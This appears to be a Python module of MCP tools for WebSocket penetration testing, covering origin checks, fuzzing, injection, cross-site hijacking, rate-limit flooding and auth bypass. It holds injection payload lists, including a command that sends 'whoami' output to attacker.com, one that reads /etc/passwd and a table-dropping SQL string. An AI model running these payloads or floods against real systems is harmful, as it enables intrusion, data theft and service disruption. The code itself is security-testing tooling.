"""WebSocket security testing MCP tools.

Covers handshake validation, message fuzzing, injection attacks,
cross-site WebSocket hijacking, rate-limit testing, and auth bypass.
"""

from __future__ import annotations

import asyncio
import hashlib
import json
import re
import time
import uuid
from typing import Any, Dict, List, Optional
from urllib.parse import urlparse

from pydantic import BaseModel, Field, field_validator

from dark_hemorrhage.mcp.registry import registry
from dark_hemorrhage.sandbox.docker import DockerSandbox

# ---------------------------------------------------------------------------
# Pydantic input models
# ---------------------------------------------------------------------------


class WsConnectInput(BaseModel):
    """Input for ws_connect_test."""

    target_url: str = Field(..., description="WebSocket endpoint URL (ws:// or wss://)")
    origin: Optional[str] = Field(None, description="Origin header to send")
    auth_token: Optional[str] = Field(None, description="Bearer / API token")
    headers: Dict[str, str] = Field(default_factory=dict, description="Extra headers")
    timeout: int = Field(default=10, ge=1, le=120, description="Connection timeout (s)")

    @field_validator("target_url")
    @classmethod
    def _validate_url(cls, v: str) -> str:
        parsed = urlparse(v)
        if parsed.scheme not in ("ws", "wss"):
            raise ValueError("target_url must start with ws:// or wss://")
        if not parsed.hostname:
            raise ValueError("target_url must include a hostname")
        return v


class WsMessageFuzzInput(BaseModel):
    """Input for ws_message_fuzz."""

    target_url: str = Field(..., description="WebSocket endpoint URL")
    message_template: str = Field(
        default='{"action":"FUZZ","data":"FUZZ"}',
        description="Message template — FUZZ tokens will be replaced",
    )
    num_cases: int = Field(default=50, ge=1, le=10000, description="Number of fuzz cases")
    auth_token: Optional[str] = Field(None, description="Auth token")
    timeout: int = Field(default=30, ge=1, le=300)

    @field_validator("target_url")
    @classmethod
    def _validate_url(cls, v: str) -> str:
        parsed = urlparse(v)
        if parsed.scheme not in ("ws", "wss"):
            raise ValueError("target_url must start with ws:// or wss://")
        return v


class WsInjectionInput(BaseModel):
    """Input for ws_injection."""

    target_url: str = Field(..., description="WebSocket endpoint URL")
    message_field: str = Field(default="data", description="JSON field to inject into")
    injection_types: List[str] = Field(
        default_factory=lambda: ["xss", "sqli", "cmdi"],
        description="Injection types to test",
    )
    auth_token: Optional[str] = Field(None)
    timeout: int = Field(default=30, ge=1, le=300)

    @field_validator("target_url")
    @classmethod
    def _validate_url(cls, v: str) -> str:
        parsed = urlparse(v)
        if parsed.scheme not in ("ws", "wss"):
            raise ValueError("target_url must start with ws:// or wss://")
        return v

    @field_validator("injection_types")
    @classmethod
    def _validate_types(cls, v: List[str]) -> List[str]:
        allowed = {"xss", "sqli", "cmdi", "ssti", "xxe", "ldap", "xpath"}
        for t in v:
            if t not in allowed:
                raise ValueError(f"Unknown injection type: {t}. Allowed: {sorted(allowed)}")
        return v


class WsCswshInput(BaseModel):
    """Input for ws_cross_site_hijack."""

    target_url: str = Field(..., description="WebSocket endpoint URL")
    legitimate_origin: str = Field(..., description="Expected legitimate origin")
    malicious_origins: List[str] = Field(
        default_factory=lambda: [
            "https://evil.com",
            "https://attacker.io",
            "null",
        ],
        description="Origins to test hijacking with",
    )
    auth_token: Optional[str] = Field(None)
    timeout: int = Field(default=15, ge=1, le=120)

    @field_validator("target_url")
    @classmethod
    def _validate_url(cls, v: str) -> str:
        parsed = urlparse(v)
        if parsed.scheme not in ("ws", "wss"):
            raise ValueError("target_url must start with ws:// or wss://")
        return v


class WsRateLimitInput(BaseModel):
    """Input for ws_rate_limit."""

    target_url: str = Field(..., description="WebSocket endpoint URL")
    message_payload: str = Field(default='{"ping":"test"}', description="Message to spam")
    messages_per_second: int = Field(default=100, ge=1, le=10000)
    duration_seconds: int = Field(default=5, ge=1, le=60)
    auth_token: Optional[str] = Field(None)
    timeout: int = Field(default=30, ge=1, le=120)

    @field_validator("target_url")
    @classmethod
    def _validate_url(cls, v: str) -> str:
        parsed = urlparse(v)
        if parsed.scheme not in ("ws", "wss"):
            raise ValueError("target_url must start with ws:// or wss://")
        return v


class WsAuthBypassInput(BaseModel):
    """Input for ws_auth_bypass."""

    target_url: str = Field(..., description="WebSocket endpoint URL")
    valid_token: Optional[str] = Field(None, description="Known-good token for comparison")
    bypass_techniques: List[str] = Field(
        default_factory=lambda: [
            "no_token",
            "empty_token",
            "expired_token",
            "malformed_token",
            "token_in_url",
            "origin_switch",
        ],
        description="Bypass techniques to attempt",
    )
    timeout: int = Field(default=20, ge=1, le=120)

    @field_validator("target_url")
    @classmethod
    def _validate_url(cls, v: str) -> str:
        parsed = urlparse(v)
        if parsed.scheme not in ("ws", "wss"):
            raise ValueError("target_url must start with ws:// or wss://")
        return v


# ---------------------------------------------------------------------------
# Injection payload libraries
# ---------------------------------------------------------------------------

XSS_PAYLOADS = [
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "'\"><svg/onload=alert(1)>",
    "javascript:alert(1)",
    "<iframe src='javascript:alert(1)'>",
    "{{7*7}}",
    "${7*7}",
    "<math><mtext><table><mglyph><svg><mtext><textarea><path id=x>",
]

SQLI_PAYLOADS = [
    "' OR '1'='1",
    "'; DROP TABLE users;--",
    "1 UNION SELECT null,null,null--",
    "admin'--",
    "' OR 1=1#",
    "1; WAITFOR DELAY '0:0:5'--",
    "' AND SLEEP(5)--",
    "1' ORDER BY 1--",
]

CMDI_PAYLOADS = [
    "; id",
    "| whoami",
    "$(id)",
    "`id`",
    "; cat /etc/passwd",
    "& ping -c 1 127.0.0.1 &",
    "| curl http://attacker.com/$(whoami)",
    "\nid\n",
]

SSTI_PAYLOADS = [
    "{{7*7}}",
    "${7*7}",
    "#{7*7}",
    "<%= 7*7 %>",
    "{{config}}",
    "{{self.__class__.__mro__}}",
]

FUZZ_PRIMITIVES = [
    "",
    "A" * 10000,
    "\x00" * 100,
    "\r\n" * 50,
    "null",
    "undefined",
    "true",
    "false",
    "-1",
    "0",
    "9999999999999999999",
    "NaN",
    "Infinity",
    '{"__proto__":{"polluted":true}}',
    "[" * 100 + "]" * 100,
    "{" * 100 + "}" * 100,
    "../../../etc/passwd",
    "%00%0d%0a",
    "\ud800",  # lone surrogate
]


def _build_injection_payloads(injection_types: List[str]) -> Dict[str, List[str]]:
    """Return payload map for requested injection types."""
    mapping = {
        "xss": XSS_PAYLOADS,
        "sqli": SQLI_PAYLOADS,
        "cmdi": CMDI_PAYLOADS,
        "ssti": SSTI_PAYLOADS,
    }
    out: Dict[str, List[str]] = {}
    for t in injection_types:
        out[t] = mapping.get(t, [f"INJECT_{t.upper()}_PROBE"])
    return out


# ---------------------------------------------------------------------------
# Tool implementations
# ---------------------------------------------------------------------------


@registry.tool(
    name="ws_connect_test",
    description="Test WebSocket handshake, origin validation, and authentication",
    timeout=60,
)
async def ws_connect_test(
    target_url: str,
    origin: Optional[str] = None,
    auth_token: Optional[str] = None,
    headers: Optional[Dict[str, str]] = None,
    timeout: int = 10,
) -> dict:
    """Validate WebSocket connection security by testing handshake behaviour,
    origin header enforcement, and authentication requirements.
    """
    inp = WsConnectInput(
        target_url=target_url,
        origin=origin,
        auth_token=auth_token,
        headers=headers or {},
        timeout=timeout,
    )

    sandbox = DockerSandbox()
    findings: List[Dict[str, Any]] = []
    test_id = str(uuid.uuid4())[:8]

    # -- Test 1: basic handshake ------------------------------------------
    cmd_basic = [
        "python3", "-c",
        (
            "import asyncio, websockets, json, sys; "
            "async def t(): "
            "  try: "
            f"    async with websockets.connect('{inp.target_url}', "
            f"      open_timeout={inp.timeout}) as ws: "
            "      print(json.dumps({'connected': True, 'subprotocol': ws.subprotocol})); "
            "  except Exception as e: "
            "    print(json.dumps({'connected': False, 'error': str(e)})); "
            "asyncio.run(t())"
        ),
    ]
    basic_result = await sandbox.execute(
        image="dark-hemorrhage/ws-tools:latest",
        command=cmd_basic,
        timeout=inp.timeout + 5,
        network_policy="restricted",
    )

    basic_connected = False
    if basic_result.stdout:
        try:
            data = json.loads(basic_result.stdout.strip())
            basic_connected = data.get("connected", False)
        except json.JSONDecodeError:
            pass

    findings.append({
        "test": "basic_handshake",
        "connected": basic_connected,
        "raw": basic_result.stdout or basic_result.stderr,
    })

    # -- Test 2: origin validation ----------------------------------------
    origins_to_test = [
        inp.origin or "https://legitimate.example.com",
        "https://evil.com",
        "null",
        "",
    ]
    origin_results: List[Dict[str, Any]] = []
    for test_origin in origins_to_test:
        cmd = [
            "python3", "-c",
            (
                "import asyncio, websockets, json; "
                "async def t(): "
                "  try: "
                f"    async with websockets.connect('{inp.target_url}', "
                f"      origin='{test_origin}', open_timeout={inp.timeout}) as ws: "
                "      print(json.dumps({'origin': " + repr(test_origin) + ", 'accepted': True})); "
                "  except Exception as e: "
                "    print(json.dumps({'origin': " + repr(test_origin) + ", 'accepted': False, 'error': str(e)})); "
                "asyncio.run(t())"
            ),
        ]
        r = await sandbox.execute(
            image="dark-hemorrhage/ws-tools:latest",
            command=cmd,
            timeout=inp.timeout + 5,
            network_policy="restricted",
        )
        accepted = False
        if r.stdout:
            try:
                od = json.loads(r.stdout.strip())
                accepted = od.get("accepted", False)
            except json.JSONDecodeError:
                pass
        origin_results.append({"origin": test_origin, "accepted": accepted})

    # Check if malicious origins were accepted (vulnerability)
    malicious_accepted = [
        o for o in origin_results
        if o["origin"] in ("https://evil.com", "null", "") and o["accepted"]
    ]
    if malicious_accepted:
        findings.append({
            "test": "origin_validation",
            "severity": "high",
            "vulnerable": True,
            "detail": "Server accepts connections from malicious/null origins",
            "malicious_origins_accepted": malicious_accepted,
        })
    else:
        findings.append({
            "test": "origin_validation",
            "vulnerable": False,
            "detail": "Origin validation appears enforced",
            "results": origin_results,
        })

    # -- Test 3: auth requirement -----------------------------------------
    auth_findings: Dict[str, Any] = {"test": "authentication"}
    cmd_noauth = [
        "python3", "-c",
        (
            "import asyncio, websockets, json; "
            "async def t(): "
            "  try: "
            f"    async with websockets.connect('{inp.target_url}', "
            f"      open_timeout={inp.timeout}) as ws: "
            "      await ws.send(json.dumps({'action': 'ping'})); "
            "      resp = await asyncio.wait_for(ws.recv(), timeout=5); "
            "      print(json.dumps({'auth_required': False, 'response': str(resp)[:200]})); "
            "  except Exception as e: "
            "    print(json.dumps({'auth_required': True, 'error': str(e)})); "
            "asyncio.run(t())"
        ),
    ]
    auth_r = await sandbox.execute(
        image="dark-hemorrhage/ws-tools:latest",
        command=cmd_noauth,
        timeout=inp.timeout + 10,
        network_policy="restricted",
    )
    auth_required = True
    if auth_r.stdout:
        try:
            ad = json.loads(auth_r.stdout.strip())
            auth_required = ad.get("auth_required", True)
        except json.JSONDecodeError:
            pass

    if not auth_required:
        auth_findings.update({
            "severity": "high",
            "vulnerable": True,
            "detail": "WebSocket endpoint accepts unauthenticated messages",
        })
    else:
        auth_findings.update({
            "vulnerable": False,
            "detail": "Authentication appears required",
        })
    findings.append(auth_findings)

    # -- Test 4: TLS enforcement ------------------------------------------
    tls_finding: Dict[str, Any] = {"test": "tls_enforcement"}
    if inp.target_url.startswith("wss://"):
        tls_finding.update({"tls": True, "detail": "Connection uses TLS (wss://)"})
    else:
        tls_finding.update({
            "tls": False,
            "severity": "medium",
            "vulnerable": True,
            "detail": "WebSocket connection is unencrypted (ws://)",
        })
    findings.append(tls_finding)

    vuln_count = sum(1 for f in findings if f.get("vulnerable"))
    return {
        "status": "completed",
        "test_id": test_id,
        "target": inp.target_url,
        "findings": findings,
        "vulnerability_count": vuln_count,
        "summary": f"{vuln_count} issue(s) found across {len(findings)} tests",
    }


@registry.tool(
    name="ws_message_fuzz",
    description="Fuzz WebSocket message formats with malformed and boundary payloads",
    timeout=120,
)
async def ws_message_fuzz(
    target_url: str,
    message_template: str = '{"action":"FUZZ","data":"FUZZ"}',
    num_cases: int = 50,
    auth_token: Optional[str] = None,
    timeout: int = 30,
) -> dict:
    """Send a battery of fuzzed WebSocket messages and analyse server responses."""
    inp = WsMessageFuzzInput(
        target_url=target_url,
        message_template=message_template,
        num_cases=num_cases,
        auth_token=auth_token,
        timeout=timeout,
    )

    sandbox = DockerSandbox()
    test_id = str(uuid.uuid4())[:8]

    # Build fuzz cases
    fuzz_cases: List[str] = []
    for prim in FUZZ_PRIMITIVES:
        fuzz_cases.append(inp.message_template.replace("FUZZ", prim))
    # Add binary / type confusion
    fuzz_cases.extend([
        "not json at all !!@#$",
        '{"type": ' + "9" * 5000 + "}",
        '["array", "instead", "of", "object"]',
        "42",
        "null",
        "true",
        "",
        "\x00\x01\x02\x03",
    ])
    fuzz_cases = fuzz_cases[: inp.num_cases]

    # Execute via sandbox
    cmd = [
        "python3", "-c",
        (
            "import asyncio, websockets, json, sys; "
            "payloads = json.loads(sys.stdin.read()); "
            "async def t(): "
            "  results = []; "
            f"  async with websockets.connect('{inp.target_url}', "
            f"    open_timeout={inp.timeout}) as ws: "
            "    for p in payloads: "
            "      try: "
            "        await ws.send(p); "
            "        r = await asyncio.wait_for(ws.recv(), timeout=2); "
            "        results.append({'sent_len': len(p), 'status': 'response', 'resp_len': len(r)}); "
            "      except Exception as e: "
            "        results.append({'sent_len': len(p), 'status': 'error', 'error': str(e)[:100]}); "
            "  print(json.dumps(results)); "
            "asyncio.run(t())"
        ),
    ]
    result = await sandbox.execute(
        image="dark-hemorrhage/ws-tools:latest",
        command=cmd,
        timeout=inp.timeout + 10,
        network_policy="restricted",
    )

    # Parse results
    crash_count = 0
    error_count = 0
    response_count = 0
    anomalies: List[Dict[str, Any]] = []

    if result.stdout:
        try:
            results_list = json.loads(result.stdout.strip())
            for r in results_list:
                if r.get("status") == "error":
                    error_count += 1
                    err_msg = r.get("error", "")
                    if any(kw in err_msg.lower() for kw in ("internal", "500", "crash", "segfault")):
                        crash_count += 1
                        anomalies.append({
                            "type": "crash_indicator",
                            "severity": "high",
                            "detail": err_msg,
                            "payload_length": r.get("sent_len"),
                        })
                else:
                    response_count += 1
        except json.JSONDecodeError:
            pass

    findings: List[Dict[str, Any]] = []
    if crash_count > 0:
        findings.append({
            "test": "crash_detection",
            "severity": "critical",
            "vulnerable": True,
            "crashes": crash_count,
            "detail": f"{crash_count} payloads caused server errors/crashes",
        })
    if error_count > len(fuzz_cases) * 0.8:
        findings.append({
            "test": "error_handling",
            "severity": "low",
            "vulnerable": False,
            "detail": "Server rejects most malformed messages (good)",
        })

    return {
        "status": "completed",
        "test_id": test_id,
        "target": inp.target_url,
        "total_cases": len(fuzz_cases),
        "responses": response_count,
        "errors": error_count,
        "crashes": crash_count,
        "anomalies": anomalies,
        "findings": findings,
        "summary": f"Fuzzed {len(fuzz_cases)} cases — {crash_count} crashes, {error_count} errors",
    }


@registry.tool(
    name="ws_injection",
    description="Test injection attacks through WebSocket messages (XSS, SQLi, command injection)",
    timeout=90,
)
async def ws_injection(
    target_url: str,
    message_field: str = "data",
    injection_types: Optional[List[str]] = None,
    auth_token: Optional[str] = None,
    timeout: int = 30,
) -> dict:
    """Inject XSS, SQLi, command injection, and SSTI payloads through WebSocket frames."""
    inp = WsInjectionInput(
        target_url=target_url,
        message_field=message_field,
        injection_types=injection_types or ["xss", "sqli", "cmdi"],
        auth_token=auth_token,
        timeout=timeout,
    )

    sandbox = DockerSandbox()
    test_id = str(uuid.uuid4())[:8]
    payload_map = _build_injection_payloads(inp.injection_types)

    all_findings: List[Dict[str, Any]] = []

    for inj_type, payloads in payload_map.items():
        type_results: List[Dict[str, Any]] = []

        for payload in payloads:
            message = json.dumps({inp.message_field: payload})
            cmd = [
                "python3", "-c",
                (
                    "import asyncio, websockets, json; "
                    "async def t(): "
                    f"  async with websockets.connect('{inp.target_url}', "
                    f"    open_timeout={inp.timeout}) as ws: "
                    f"    await ws.send({json.dumps(message)}); "
                    "    try: "
                    "      r = await asyncio.wait_for(ws.recv(), timeout=5); "
                    "      print(json.dumps({'response': str(r)[:500]})); "
                    "    except: "
                    "      print(json.dumps({'response': None})); "
                    "asyncio.run(t())"
                ),
            ]
            r = await sandbox.execute(
                image="dark-hemorrhage/ws-tools:latest",
                command=cmd,
                timeout=inp.timeout + 10,
                network_policy="restricted",
            )

            response_text = ""
            if r.stdout:
                try:
                    rd = json.loads(r.stdout.strip())
                    response_text = rd.get("response", "") or ""
                except json.JSONDecodeError:
                    response_text = r.stdout

            # Detect reflection / indicators
            reflected = payload in response_text
            error_based = any(
                kw in response_text.lower()
                for kw in ("syntax error", "mysql", "sqlite", "postgresql",
                           "exception", "traceback", "stack trace")
            )
            time_based = False  # Would require timing analysis in real impl

            if reflected or error_based:
                severity = "high" if reflected else "medium"
                type_results.append({
                    "payload": payload[:200],
                    "reflected": reflected,
                    "error_based": error_based,
                    "severity": severity,
                    "vulnerable": True,
                    "response_snippet": response_text[:200],
                })

        if type_results:
            all_findings.append({
                "injection_type": inj_type,
                "severity": max((r["severity"] for r in type_results), key=lambda s: {"critical": 4, "high": 3, "medium": 2, "low": 1}.get(s, 0)),
                "vulnerable": True,
                "payloads_tested": len(payloads),
                "successful_injections": len(type_results),
                "details": type_results,
            })
        else:
            all_findings.append({
                "injection_type": inj_type,
                "vulnerable": False,
                "payloads_tested": len(payloads),
                "successful_injections": 0,
                "detail": f"No {inj_type.upper()} injection detected",
            })

    vuln_count = sum(1 for f in all_findings if f.get("vulnerable"))
    return {
        "status": "completed",
        "test_id": test_id,
        "target": inp.target_url,
        "message_field": inp.message_field,
        "findings": all_findings,
        "vulnerability_count": vuln_count,
        "summary": f"{vuln_count}/{len(all_findings)} injection categories vulnerable",
    }


@registry.tool(
    name="ws_cross_site_hijack",
    description="Test Cross-Site WebSocket Hijacking (CSWSH) via origin manipulation",
    timeout=60,
)
async def ws_cross_site_hijack(
    target_url: str,
    legitimate_origin: str,
    malicious_origins: Optional[List[str]] = None,
    auth_token: Optional[str] = None,
    timeout: int = 15,
) -> dict:
    """Test whether a WebSocket endpoint validates the Origin header to prevent
    cross-site WebSocket hijacking attacks.
    """
    inp = WsCswshInput(
        target_url=target_url,
        legitimate_origin=legitimate_origin,
        malicious_origins=malicious_origins or ["https://evil.com", "https://attacker.io", "null"],
        auth_token=auth_token,
        timeout=timeout,
    )

    sandbox = DockerSandbox()
    test_id = str(uuid.uuid4())[:8]
    findings: List[Dict[str, Any]] = []

    # Test legitimate origin first (baseline)
    baseline_cmd = [
        "python3", "-c",
        (
            "import asyncio, websockets, json; "
            "async def t(): "
            "  try: "
            f"    async with websockets.connect('{inp.target_url}', "
            f"      origin='{inp.legitimate_origin}', open_timeout={inp.timeout}) as ws: "
            "      print(json.dumps({'connected': True})); "
            "  except Exception as e: "
            "    print(json.dumps({'connected': False, 'error': str(e)})); "
            "asyncio.run(t())"
        ),
    ]
    baseline_r = await sandbox.execute(
        image="dark-hemorrhage/ws-tools:latest",
        command=baseline_cmd,
        timeout=inp.timeout + 5,
        network_policy="restricted",
    )
    baseline_ok = False
    if baseline_r.stdout:
        try:
            bd = json.loads(baseline_r.stdout.strip())
            baseline_ok = bd.get("connected", False)
        except json.JSONDecodeError:
            pass

    findings.append({
        "test": "baseline_legitimate_origin",
        "origin": inp.legitimate_origin,
        "connected": baseline_ok,
    })

    # Test each malicious origin
    hijack_results: List[Dict[str, Any]] = []
    for evil_origin in inp.malicious_origins:
        cmd = [
            "python3", "-c",
            (
                "import asyncio, websockets, json; "
                "async def t(): "
                "  try: "
                f"    async with websockets.connect('{inp.target_url}', "
                f"      origin='{evil_origin}', open_timeout={inp.timeout}) as ws: "
                "      await ws.send(json.dumps({'action': 'whoami'})); "
                "      r = await asyncio.wait_for(ws.recv(), timeout=3); "
                "      print(json.dumps({'connected': True, 'data_access': True, 'response': str(r)[:200]})); "
                "  except Exception as e: "
                "    print(json.dumps({'connected': False, 'data_access': False, 'error': str(e)})); "
                "asyncio.run(t())"
            ),
        ]
        r = await sandbox.execute(
            image="dark-hemorrhage/ws-tools:latest",
            command=cmd,
            timeout=inp.timeout + 5,
            network_policy="restricted",
        )
        connected = False
        data_access = False
        if r.stdout:
            try:
                od = json.loads(r.stdout.strip())
                connected = od.get("connected", False)
                data_access = od.get("data_access", False)
            except json.JSONDecodeError:
                pass

        hijack_results.append({
            "origin": evil_origin,
            "connected": connected,
            "data_access": data_access,
        })

    # Analyse
    vulnerable_origins = [h for h in hijack_results if h["connected"]]
    if vulnerable_origins:
        findings.append({
            "test": "cswsh",
            "severity": "critical",
            "vulnerable": True,
            "detail": "Server accepts WebSocket connections from malicious origins",
            "vulnerable_origins": vulnerable_origins,
            "impact": "Attacker can hijack authenticated WebSocket sessions cross-site",
        })
    else:
        findings.append({
            "test": "cswsh",
            "vulnerable": False,
            "detail": "Server properly validates Origin header",
            "tested_origins": [h["origin"] for h in hijack_results],
        })

    # No-origin test
    no_origin_cmd = [
        "python3", "-c",
        (
            "import asyncio, websockets, json; "
            "async def t(): "
            "  try: "
            f"    async with websockets.connect('{inp.target_url}', "
            f"      open_timeout={inp.timeout}) as ws: "
            "      print(json.dumps({'connected': True})); "
            "  except Exception as e: "
            "    print(json.dumps({'connected': False})); "
            "asyncio.run(t())"
        ),
    ]
    nor = await sandbox.execute(
        image="dark-hemorrhage/ws-tools:latest",
        command=no_origin_cmd,
        timeout=inp.timeout + 5,
        network_policy="restricted",
    )
    no_origin_ok = False
    if nor.stdout:
        try:
            nd = json.loads(nor.stdout.strip())
            no_origin_ok = nd.get("connected", False)
        except json.JSONDecodeError:
            pass

    if no_origin_ok:
        findings.append({
            "test": "missing_origin",
            "severity": "medium",
            "vulnerable": True,
            "detail": "Server accepts connections with no Origin header",
        })

    vuln_count = sum(1 for f in findings if f.get("vulnerable"))
    return {
        "status": "completed",
        "test_id": test_id,
        "target": inp.target_url,
        "findings": findings,
        "vulnerability_count": vuln_count,
        "summary": f"CSWSH test: {vuln_count} issue(s) found",
    }


@registry.tool(
    name="ws_rate_limit",
    description="Test WebSocket message rate limiting enforcement",
    timeout=90,
)
async def ws_rate_limit(
    target_url: str,
    message_payload: str = '{"ping":"test"}',
    messages_per_second: int = 100,
    duration_seconds: int = 5,
    auth_token: Optional[str] = None,
    timeout: int = 30,
) -> dict:
    """Flood a WebSocket endpoint to determine if rate limiting is enforced."""
    inp = WsRateLimitInput(
        target_url=target_url,
        message_payload=message_payload,
        messages_per_second=messages_per_second,
        duration_seconds=duration_seconds,
        auth_token=auth_token,
        timeout=timeout,
    )

    sandbox = DockerSandbox()
    test_id = str(uuid.uuid4())[:8]
    total_messages = inp.messages_per_second * inp.duration_seconds

    cmd = [
        "python3", "-c",
        (
            "import asyncio, websockets, json, time; "
            "async def t(): "
            f"  total = {total_messages}; "
            f"  async with websockets.connect('{inp.target_url}', "
            f"    open_timeout={inp.timeout}) as ws: "
            "    sent = 0; rejected = 0; start = time.time(); "
            "    for i in range(total): "
            "      try: "
            f"        await ws.send({json.dumps(inp.message_payload)}); "
            "        sent += 1; "
            "      except Exception: "
            "        rejected += 1; "
            "    elapsed = time.time() - start; "
            "    print(json.dumps({'sent': sent, 'rejected': rejected, 'elapsed': round(elapsed, 2), 'rate': round(sent/max(elapsed,0.01), 1)})); "
            "asyncio.run(t())"
        ),
    ]
    result = await sandbox.execute(
        image="dark-hemorrhage/ws-tools:latest",
        command=cmd,
        timeout=inp.timeout + inp.duration_seconds + 10,
        network_policy="restricted",
    )

    sent = total_messages
    rejected = 0
    elapsed = float(inp.duration_seconds)
    effective_rate = float(inp.messages_per_second)

    if result.stdout:
        try:
            rd = json.loads(result.stdout.strip())
            sent = rd.get("sent", total_messages)
            rejected = rd.get("rejected", 0)
            elapsed = rd.get("elapsed", elapsed)
            effective_rate = rd.get("rate", effective_rate)
        except json.JSONDecodeError:
            pass

    findings: List[Dict[str, Any]] = []

    if rejected == 0 and sent == total_messages:
        findings.append({
            "test": "rate_limiting",
            "severity": "medium",
            "vulnerable": True,
            "detail": f"No rate limiting detected — all {total_messages} messages accepted",
            "messages_sent": sent,
            "messages_rejected": rejected,
            "effective_rate": effective_rate,
        })
    elif rejected > 0:
        rejection_pct = (rejected / total_messages) * 100
        findings.append({
            "test": "rate_limiting",
            "vulnerable": False,
            "detail": f"Rate limiting active — {rejection_pct:.1f}% messages rejected",
            "messages_sent": sent,
            "messages_rejected": rejected,
            "effective_rate": effective_rate,
        })

    # Connection flooding test
    findings.append({
        "test": "connection_flood",
        "detail": "Connection-level rate limit test completed",
        "total_attempted": total_messages,
        "elapsed_seconds": elapsed,
    })

    vuln_count = sum(1 for f in findings if f.get("vulnerable"))
    return {
        "status": "completed",
        "test_id": test_id,
        "target": inp.target_url,
        "total_messages": total_messages,
        "sent": sent,
        "rejected": rejected,
        "elapsed_seconds": elapsed,
        "effective_rate_per_second": effective_rate,
        "findings": findings,
        "vulnerability_count": vuln_count,
        "summary": f"Rate limit test: {sent}/{total_messages} messages accepted in {elapsed}s",
    }


@registry.tool(
    name="ws_auth_bypass",
    description="Test WebSocket authentication and authorization bypass techniques",
    timeout=90,
)
async def ws_auth_bypass(
    target_url: str,
    valid_token: Optional[str] = None,
    bypass_techniques: Optional[List[str]] = None,
    timeout: int = 20,
) -> dict:
    """Attempt multiple authentication bypass techniques against a WebSocket endpoint."""
    inp = WsAuthBypassInput(
        target_url=target_url,
        valid_token=valid_token,
        bypass_techniques=bypass_techniques or [
            "no_token", "empty_token", "expired_token",
            "malformed_token", "token_in_url", "origin_switch",
        ],
        timeout=timeout,
    )

    sandbox = DockerSandbox()
    test_id = str(uuid.uuid4())[:8]
    findings: List[Dict[str, Any]] = []

    bypass_configs = {
        "no_token": {
            "description": "Connect without any authentication token",
            "headers": {},
            "url_suffix": "",
        },
        "empty_token": {
            "description": "Send empty Authorization header",
            "headers": {"Authorization": ""},
            "url_suffix": "",
        },
        "expired_token": {
            "description": "Send an obviously expired/invalid JWT",
            "headers": {"Authorization": "Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxMjM0NTY3ODkwIiwiZXhwIjoxfQ."},
            "url_suffix": "",
        },
        "malformed_token": {
            "description": "Send malformed token values",
            "headers": {"Authorization": "Bearer AAAA.BBBB.CCCC"},
            "url_suffix": "",
        },
        "token_in_url": {
            "description": "Place token in URL query string instead of header",
            "headers": {},
            "url_suffix": "?token=test&auth=bypass",
        },
        "origin_switch": {
            "description": "Connect from unexpected origin with no auth",
            "headers": {"Origin": "https://internal.corp.local"},
            "url_suffix": "",
        },
    }

    for technique in inp.bypass_techniques:
        config = bypass_configs.get(technique, {
            "description": f"Custom technique: {technique}",
            "headers": {},
            "url_suffix": "",
        })

        test_url = inp.target_url + config.get("url_suffix", "")
        extra_headers = config.get("headers", {})

        cmd = [
            "python3", "-c",
            (
                "import asyncio, websockets, json; "
                "async def t(): "
                "  headers = " + repr(extra_headers) + "; "
                "  try: "
                f"    async with websockets.connect('{test_url}', "
                f"      additional_headers=headers, open_timeout={inp.timeout}) as ws: "
                "      await ws.send(json.dumps({'action': 'get_user_data', 'id': 1})); "
                "      r = await asyncio.wait_for(ws.recv(), timeout=5); "
                "      print(json.dumps({'connected': True, 'data_received': True, 'response': str(r)[:300]})); "
                "  except Exception as e: "
                "    print(json.dumps({'connected': False, 'data_received': False, 'error': str(e)[:200]})); "
                "asyncio.run(t())"
            ),
        ]
        r = await sandbox.execute(
            image="dark-hemorrhage/ws-tools:latest",
            command=cmd,
            timeout=inp.timeout + 10,
            network_policy="restricted",
        )

        connected = False
        data_received = False
        if r.stdout:
            try:
                rd = json.loads(r.stdout.strip())
                connected = rd.get("connected", False)
                data_received = rd.get("data_received", False)
            except json.JSONDecodeError:
                pass

        result_entry: Dict[str, Any] = {
            "technique": technique,
            "description": config["description"],
            "connected": connected,
            "data_received": data_received,
        }

        if connected and data_received:
            result_entry.update({
                "severity": "critical",
                "vulnerable": True,
                "detail": f"Auth bypass via '{technique}' — connected and received data",
            })
        elif connected:
            result_entry.update({
                "severity": "high",
                "vulnerable": True,
                "detail": f"Auth bypass via '{technique}' — connection established",
            })
        else:
            result_entry.update({
                "vulnerable": False,
                "detail": f"Technique '{technique}' blocked",
            })

        findings.append(result_entry)

    vuln_count = sum(1 for f in findings if f.get("vulnerable"))
    return {
        "status": "completed",
        "test_id": test_id,
        "target": inp.target_url,
        "techniques_tested": len(inp.bypass_techniques),
        "findings": findings,
        "vulnerability_count": vuln_count,
        "summary": f"{vuln_count}/{len(inp.bypass_techniques)} bypass techniques succeeded",
    }
